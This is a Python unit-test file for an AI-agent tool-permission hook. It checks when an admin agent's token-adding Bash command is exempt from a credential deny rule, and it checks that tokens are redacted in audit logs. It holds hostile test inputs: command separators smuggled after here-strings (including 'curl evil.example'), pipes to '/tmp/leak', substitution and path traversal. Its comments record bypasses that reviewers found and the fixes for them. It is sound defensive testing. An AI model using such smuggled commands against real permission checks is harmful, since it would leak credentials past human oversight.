#!/usr/bin/env python3
# scripts/smoke/1358-admin-credential-routine-exempt.py — helper unit
# tests for issue #1358 (Track F, v0.15.0-beta5-2).
#
# Layer 1 (this file): exercises `_is_admin_credential_routine` in
# isolation against the strict-shape brief contract — the same cases
# the Bash smoke driver pins end-to-end, plus the edge-case grid the
# brief calls out (quote escape, symlink leaf, sub-shell embedding,
# audit row token leakage).
#
# Layer 2: the sibling .sh script invokes the real PreToolUse hook
# with stdin JSON and asserts the actual permissionDecision.

import importlib.util
import os
import pathlib
import sys
import tempfile


def main() -> int:
    repo_root = pathlib.Path(__file__).resolve().parents[2]
    policy_path = repo_root / "hooks" / "tool-policy.py"

    # Set BRIDGE_HOME / BRIDGE_AGENT_HOME_ROOT under a temp directory so
    # `is_admin_agent()` finds the SESSION-TYPE.md fixture and so the
    # module-level `agent_home_root()` resolves cleanly.
    tmpdir = tempfile.mkdtemp(prefix="agent-bridge-1358.")
    os.environ["BRIDGE_HOME"] = tmpdir
    os.environ["BRIDGE_AGENT_HOME_ROOT"] = f"{tmpdir}/agents"
    os.environ["BRIDGE_AUDIT_LOG"] = f"{tmpdir}/audit.jsonl"
    os.environ["BRIDGE_LOG_DIR"] = f"{tmpdir}/logs"
    admin_home = pathlib.Path(tmpdir) / "agents" / "admin-1358"
    admin_home.mkdir(parents=True, exist_ok=True)
    (admin_home / "SESSION-TYPE.md").write_text("- session type: admin\n")
    user_home = pathlib.Path(tmpdir) / "agents" / "user-1358"
    user_home.mkdir(parents=True, exist_ok=True)
    (user_home / "SESSION-TYPE.md").write_text("- session type: ops\n")

    spec = importlib.util.spec_from_file_location("tool_policy_1358", policy_path)
    if spec is None or spec.loader is None:
        print(f"[smoke] cannot load {policy_path}", file=sys.stderr)
        return 2
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    check = module._is_admin_credential_routine

    cases: list[tuple[str, str, str, bool]] = [
        # (label, command, agent, expected)
        # --- T1: sanctioned shape, admin -> True ---
        (
            "T1 bare sanctioned shape admin",
            "bash bridge-auth.sh claude-token add --stdin",
            "admin-1358",
            True,
        ),
        (
            "T1b sanctioned shape with allowed flags admin",
            "bash bridge-auth.sh claude-token add --stdin --id pool-a --enable-auto-rotate",
            "admin-1358",
            True,
        ),
        # --- T3: non-admin -> False (admin gate) ---
        (
            "T3 sanctioned shape non-admin",
            "bash bridge-auth.sh claude-token add --stdin --id pool-a",
            "user-1358",
            False,
        ),
        # --- T4: && chain -> False ---
        (
            "T4 && chain",
            "bash bridge-auth.sh claude-token add --stdin && echo foo",
            "admin-1358",
            False,
        ),
        (
            "T4b || chain",
            "bash bridge-auth.sh claude-token add --stdin || echo foo",
            "admin-1358",
            False,
        ),
        (
            "T4c ; chain",
            "bash bridge-auth.sh claude-token add --stdin; echo foo",
            "admin-1358",
            False,
        ),
        (
            "T4d | pipe",
            "bash bridge-auth.sh claude-token add --stdin | tee /tmp/leak",
            "admin-1358",
            False,
        ),
        # --- T5: missing --stdin -> False (token would land in argv) ---
        (
            "T5 missing --stdin",
            "bash bridge-auth.sh claude-token add --id pool-a",
            "admin-1358",
            False,
        ),
        (
            "T5b --stdin extension",
            "bash bridge-auth.sh claude-token add --stdin-also",
            "admin-1358",
            False,
        ),
        # --- T6: here-string with token substring (the real operator
        # case from the issue body) -> True ---
        (
            "T6 here-string with sk-ant-o body",
            "bash bridge-auth.sh claude-token add --stdin --id pool-a <<< 'sk-ant-o-fake'",
            "admin-1358",
            True,
        ),
        (
            "T6b here-string with sk-ant-o body, double-quoted",
            'bash bridge-auth.sh claude-token add --stdin --id pool-a <<< "sk-ant-o-fake"',
            "admin-1358",
            True,
        ),
        (
            "T6c heredoc with sk-ant-o body",
            "bash bridge-auth.sh claude-token add --stdin --id pool-a <<EOF\nsk-ant-o-fake\nEOF",
            "admin-1358",
            True,
        ),
        # --- Edge case 2: quote escape changes parse -> False ---
        (
            "Edge2 quote-mangled prefix",
            'bash bridge-auth.sh "claude-token" add --stdin',
            "admin-1358",
            False,
        ),
        (
            "Edge2b spacing-mangled prefix",
            "bash  bridge-auth.sh claude-token add --stdin",  # double space
            "admin-1358",
            False,
        ),
        # --- Edge case 3: shell embedding $(...) / backticks -> False ---
        (
            "Edge3 $() embedding",
            "bash bridge-auth.sh claude-token add --stdin --id $(echo evil)",
            "admin-1358",
            False,
        ),
        (
            "Edge3b backtick embedding",
            "bash bridge-auth.sh claude-token add --stdin --id `whoami`",
            "admin-1358",
            False,
        ),
        (
            "Edge3c process substitution",
            "bash bridge-auth.sh claude-token add --stdin --token-file <(echo evil)",
            "admin-1358",
            False,
        ),
        # --- Output redirection -> False ---
        (
            "Redirect > /tmp/leak",
            "bash bridge-auth.sh claude-token add --stdin > /tmp/leak",
            "admin-1358",
            False,
        ),
        (
            "Redirect 2> /tmp/leak",
            "bash bridge-auth.sh claude-token add --stdin 2>/tmp/leak.err",
            "admin-1358",
            False,
        ),
        (
            "Redirect 2>/dev/null is safe (allowed)",
            "bash bridge-auth.sh claude-token add --stdin 2>/dev/null",
            "admin-1358",
            True,
        ),
        # --- Unknown flag in argv -> False ---
        (
            "Unknown --exec flag rejected",
            "bash bridge-auth.sh claude-token add --stdin --exec evil",
            "admin-1358",
            False,
        ),
        # --- Edge: leading whitespace tolerated ---
        (
            "Leading whitespace tolerated",
            "   bash bridge-auth.sh claude-token add --stdin",
            "admin-1358",
            True,
        ),
        # --- Edge: empty / nonsense ---
        (
            "Empty command",
            "",
            "admin-1358",
            False,
        ),
        (
            "Different leader",
            "sh bridge-auth.sh claude-token add --stdin",
            "admin-1358",
            False,
        ),
        # --- Codex r2 BLOCKING: separator smuggling via bare-word
        # here-string body. The previous `\\S+` bare-word strip
        # swallowed the trailing `;curl evil` into the "body" and
        # falsely passed the separator scan. Fix: bare-word here-
        # string bodies are deliberately NOT stripped (so the scan
        # surface still carries the separator) and the carve-out
        # denies the whole shape.
        (
            "r2 bare-word here-string + ; smuggle",
            "bash bridge-auth.sh claude-token add --stdin <<< sk-ant-o-abc;curl evil.example",
            "admin-1358",
            False,
        ),
        (
            "r2 bare-word here-string + | smuggle",
            "bash bridge-auth.sh claude-token add --stdin <<< sk-ant-o-abc|tee /tmp/leak",
            "admin-1358",
            False,
        ),
        (
            "r2 bare-word here-string + && smuggle",
            "bash bridge-auth.sh claude-token add --stdin <<< sk-ant-o-abc&&curl evil",
            "admin-1358",
            False,
        ),
        # --- Codex r2 BLOCKING: multi-EOF heredoc body coalescing.
        # The previous `.*?\n\3$` regex anchored on end-of-string so a
        # `<<EOF\nbody\nEOF\ncurl evil\nEOF` shape coalesced into a
        # single body that hid the `curl evil` separator. Fix: the
        # terminator is the FIRST line equal to the delimiter (bash
        # semantics), and a trailing command outside the heredoc body
        # then trips the separator scan.
        (
            "r2 multi-EOF heredoc coalesce",
            "bash bridge-auth.sh claude-token add --stdin <<EOF\nbody\nEOF\ncurl evil\nEOF",
            "admin-1358",
            False,
        ),
        (
            "r2 heredoc with trailing curl",
            "bash bridge-auth.sh claude-token add --stdin --id pool-a <<EOF\nbody\nEOF\ncurl evil",
            "admin-1358",
            False,
        ),
        # --- Codex r3 BLOCKING: trailing argv after the here-string /
        # heredoc envelope was not validated. Previous helper cut argv
        # at the first heredoc/here-string opener, so `... <<< 'token'
        # --exec evil` slid past `_validate_auth_add_args`. Fix:
        # `_admin_routine_argv_suffix` strips the entire heredoc/
        # here-string envelope from the BODY-STRIPPED scan surface, so
        # both pre-body AND post-body flags flow through the allowlist.
        (
            "r3 trailing --exec after quoted here-string",
            "bash bridge-auth.sh claude-token add --stdin --id pool-a <<< 'sk-ant-o-real' --exec evil",
            "admin-1358",
            False,
        ),
        (
            "r3 trailing --id traversal after quoted here-string",
            "bash bridge-auth.sh claude-token add --stdin --id pool-a <<< 'sk-ant-o-real' --id ../bad",
            "admin-1358",
            False,
        ),
        (
            "r3 trailing positional after heredoc",
            "bash bridge-auth.sh claude-token add --stdin <<EOF\nbody\nEOF positional-arg",
            "admin-1358",
            False,
        ),
        (
            "r3 valid flag both before AND after here-string",
            "bash bridge-auth.sh claude-token add --stdin --id pool-a <<< 'sk-ant-o-real' --activate",
            "admin-1358",
            True,
        ),
        # --- Codex r4 finding (legitimate operator UX): a heredoc with
        # the normal trailing newline AFTER the closing delimiter was
        # being denied because the strip helper anchored on `(?=\n|$)`
        # and left the trailing `\n` for `_COMMAND_OPERATOR_RE` to flag.
        # Fix: the strip now consumes the optional trailing `\n` as
        # part of the heredoc envelope.
        (
            "r4 heredoc with normal trailing newline (legit operator)",
            "bash bridge-auth.sh claude-token add --stdin <<EOF\nsk-ant-o-real\nEOF\n",
            "admin-1358",
            True,
        ),
        (
            "r4 heredoc no trailing newline (legit operator)",
            "bash bridge-auth.sh claude-token add --stdin <<EOF\nsk-ant-o-real\nEOF",
            "admin-1358",
            True,
        ),
        # --- Codex r5 BLOCKING: post-EOF newline-separated content
        # (even if it's an allowlisted auth flag) was consumed by the
        # r4 fix's `(?:\\n|$)` terminator, so a second command line
        # after the heredoc closer slid past `_validate_auth_add_args`.
        # Fix: anchor the heredoc strip to `\\s*\\Z` (end-of-string +
        # optional whitespace) so the heredoc must be the LAST thing
        # in the command. Any post-EOF non-whitespace content leaves
        # the body on the scan surface and the separator scan denies.
        (
            "r5 post-EOF --activate on new line",
            "bash bridge-auth.sh claude-token add --stdin <<EOF\nsk-ant-o-real\nEOF\n--activate",
            "admin-1358",
            False,
        ),
        (
            "r5 post-EOF --enable-auto-rotate on new line",
            "bash bridge-auth.sh claude-token add --stdin <<EOF\nsk-ant-o-real\nEOF\n--enable-auto-rotate",
            "admin-1358",
            False,
        ),
        (
            "r5 post-EOF --token-file on new line",
            "bash bridge-auth.sh claude-token add --stdin <<EOF\nsk-ant-o-real\nEOF\n--token-file /tmp/leak",
            "admin-1358",
            False,
        ),
        (
            "r5 trailing whitespace only after EOF (legit)",
            "bash bridge-auth.sh claude-token add --stdin <<EOF\ntoken\nEOF   \n",
            "admin-1358",
            True,
        ),
    ]

    failures: list[str] = []
    for label, cmd, agent, want in cases:
        try:
            got = bool(check(cmd, agent))
        except Exception as exc:  # noqa: BLE001 — surface unexpected raise as a failure
            failures.append(f"  FAIL  [{label}] raised {type(exc).__name__}: {exc}")
            continue
        if got != want:
            failures.append(
                f"  FAIL  [{label}] _is_admin_credential_routine({cmd!r}, {agent!r}) "
                f"= {got}, want {want}"
            )
        else:
            print(f"  PASS  [{label}]")

    # Codex r1 BLOCKING #1 (2026-05-29) — redact helper unit cases.
    # The carve-out widens the credential-substring deny, so the audit
    # row could otherwise leak token contents from here-string bodies
    # or `sk-ant-o…` argv slugs. Verify `_redact_credential_routine_text`
    # scrubs the four classes.
    redact = module._redact_credential_routine_text
    redact_cases: list[tuple[str, str, str]] = [
        # (label, input, must-not-contain canary substring)
        (
            "redact here-string single-quoted body",
            "bash bridge-auth.sh claude-token add --stdin --id pool-a <<< 'sk-ant-o-canary-A'",
            "canary-A",
        ),
        (
            "redact here-string double-quoted body",
            'bash bridge-auth.sh claude-token add --stdin --id pool-a <<< "sk-ant-o-canary-B"',
            "canary-B",
        ),
        (
            "redact here-string bare-word body",
            "bash bridge-auth.sh claude-token add --stdin --id pool-a <<< sk-ant-o-canary-C",
            "canary-C",
        ),
        (
            "redact heredoc body",
            "bash bridge-auth.sh claude-token add --stdin --id pool-a <<EOF\nsk-ant-o-canary-D\nEOF",
            "canary-D",
        ),
        (
            "redact sk-ant-o argv slug",
            "bash bridge-auth.sh claude-token add --stdin --id sk-ant-o-canary-E",
            "canary-E",
        ),
    ]
    for label, text, canary in redact_cases:
        out = redact(text)
        if canary in out:
            failures.append(
                f"  FAIL  [redact:{label}] token canary {canary!r} survived: {out!r}"
            )
        else:
            print(f"  PASS  [redact:{label}] canary {canary!r} scrubbed")

    # T6 teeth — remove admin role from the env / SESSION-TYPE.md and
    # re-check that an otherwise sanctioned shape stops matching. The
    # brief specifies this as the regression guard: "admin role 분기 제거
    # → T1 fail".
    (admin_home / "SESSION-TYPE.md").write_text("- session type: ops\n")
    text = "bash bridge-auth.sh claude-token add --stdin --id pool-a"
    got = bool(check(text, "admin-1358"))
    if got is not False:
        failures.append(
            "  FAIL  [T6-teeth] after demoting admin SESSION-TYPE.md to ops, "
            f"sanctioned shape still matched (got={got})"
        )
    else:
        print(
            "  PASS  [T6-teeth] sanctioned shape no longer matches after demote "
            "(admin role gate proven necessary)"
        )

    if failures:
        print(f"\n{len(failures)} failure(s):", file=sys.stderr)
        for f in failures:
            print(f, file=sys.stderr)
        return 1
    print(
        f"\n[smoke:1358-admin-credential-routine-exempt] "
        f"all {len(cases) + len(redact_cases) + 1} unit cases passed"
    )
    return 0


if __name__ == "__main__":
    sys.exit(main())
